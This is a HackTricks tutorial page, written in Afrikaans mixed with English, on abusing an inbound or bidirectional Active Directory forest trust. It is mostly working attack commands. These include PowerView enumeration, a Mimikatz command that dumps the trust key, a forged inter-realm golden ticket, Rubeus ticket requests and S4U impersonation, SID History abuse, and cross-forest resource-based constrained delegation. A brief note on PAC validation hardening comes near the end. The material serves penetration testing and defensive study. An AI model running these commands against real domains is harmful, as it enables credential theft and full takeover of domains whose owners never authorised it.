# Eksterne Forest-domein - Eenrigting (Inbound) of bidirectional

{{#include ../../banners/hacktricks-training.md}}

In hierdie scenario vertrou ’n eksterne domein jou (of vertrou julle mekaar), sodat jy ’n soort toegang daartoe kan verkry.

## Enumerasie

Eerstens moet jy die **trust** **enumerate**:
```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```
> `SelectiveAuthentication`/`SIDFiltering*` laat jou vinnig sien of cross-forest abuse paths (RBCD, SIDHistory) waarskynlik sal werk sonder ekstra prerequisites.<sup>[[2]](#references)</sup>

In die vorige enumeration is gevind dat die gebruiker **`crossuser`** binne die **`External Admins`**-groep is, wat **Admin access** binne die **DC van die external domain** het.

## Aanvanklike toegang

As jy **geen** **special** access van jou gebruiker in die ander domain kon vind nie, kan jy steeds teruggaan na die AD Methodology en probeer om **privesc vanaf ’n unprivileged user** te doen (byvoorbeeld dinge soos kerberoasting):

Jy kan **Powerview functions** gebruik om die **ander domain** te **enumerate** deur die `-Domain`-parameter te gebruik, soos in:
```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```
{{#ref}}
./
{{#endref}}

## Impersonation

### Aanmelding

Deur ’n gewone metode met die geloofsbriewe van die gebruiker wat toegang tot die eksterne domein het, behoort jy toegang te kan verkry:
```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```
### SID History Abuse

Jy kan ook [**SID History**](sid-history-injection.md) oor ’n forest trust misbruik.

As ’n gebruiker **van een forest na ’n ander gemigreer word** en **SID Filtering nie geaktiveer is nie**, word dit moontlik om **’n SID van die ander forest by te voeg**, en hierdie **SID** sal by die **gebruiker se token** gevoeg word wanneer daar **oor die trust geauthentiseer word**.

> [!WARNING]
> Ter herinnering: jy kan die signing key verkry met
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Jy kan met die **trusted** key ’n **TGT wat die gebruiker van die huidige domain naboots**, sign.
```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```
### Volledige manier om die gebruiker na te boots
```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```
### Cross-forest RBCD wanneer jy 'n masjienrekening in die trusting forest beheer (geen SID filtering / selective auth)

As jou foreign principal (FSP) jou in 'n groep plaas wat rekenaarobjekte in die trusting forest kan skryf (bv. `Account Operators`, 'n custom provisioning group), kan jy **Resource-Based Constrained Delegation** op 'n teikengasheer van daardie forest konfigureer en enige gebruiker daar impersonate:
```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```
Dit werk slegs wanneer **SelectiveAuthentication gedeaktiveer is** en **SID filtering** nie jou beherende SID verwyder nie. Dit is ’n vinnige laterale pad wat SIDHistory forging vermy en dikwels tydens trust-oorsigte misgekyk word.<sup>[[2]](#references)</sup>

### Verharding van PAC validation

PAC signature validation-opdaterings vir **CVE-2024-26248**/**CVE-2024-29056** voeg signing enforcement op inter-forest tickets by. In **Compatibility mode** kan forged inter-realm PAC/SIDHistory/S4U-paaie steeds op ongepatchte DCs werk. In **Enforcement mode** word unsigned of gemanipuleerde PAC-data wat ’n forest trust kruis, verwerp tensy jy ook die target forest trust key besit. Registry overrides (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) kan dit verswak solank hulle beskikbaar bly.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Microsoft KB5037754 – PAC validation-veranderinge vir CVE-2024-26248 & CVE-2024-29056](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [MS-PAC-spesifikasie – besonderhede oor SID filtering & claims transformation](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
